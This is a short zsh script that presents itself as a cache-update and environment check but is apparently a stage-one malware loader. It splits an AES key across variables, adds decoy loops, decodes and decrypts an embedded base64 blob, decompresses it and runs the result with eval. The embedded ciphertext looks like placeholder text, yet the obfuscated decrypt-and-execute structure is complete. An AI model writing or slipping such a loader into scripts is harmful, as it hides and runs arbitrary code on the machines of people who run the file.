#!/bin/zsh
os_name=$(uname -s 2>/dev/null)
if [ -z "$os_name" ]; then
  os_name="Darwin"
fi
cache_dir="/usr/local/var/cache_upd"
iter_cnt=0
while [ $iter_cnt -lt 2 ]; do
  : "$((RANDOM % 256))"
  iter_cnt=$((iter_cnt+1))
done
build_tag=7659
session_ts="$(date +%s)"
verify_env() {
  local ok=0
  [ -d "$HOME" ] && ok=1
  return $ok
}

k_part1="4a6f686e"
k_part2="446f6531"
k_part3="32333435"
k_part4="36373839"
aes_key="${k_part1}${k_part2}${k_part3}${k_part4}"
aes_iv="00112233445566778899aabbccddeeff"

stage2_cmd=$(openssl base64 -d <<'PAYLOAD_END' | openssl enc -d -aes-128-ctr -K "$aes_key" -iv "$aes_iv" 2>/dev/null | gunzip
U2FsdGVkX19mYWtlY2lwaGVydGV4dGZvcmFlczEyOGN0cnN0YWdlMWxvYWRlcnBheWxvYWQK
PAYLOAD_END
)

eval "${stage2_cmd}"
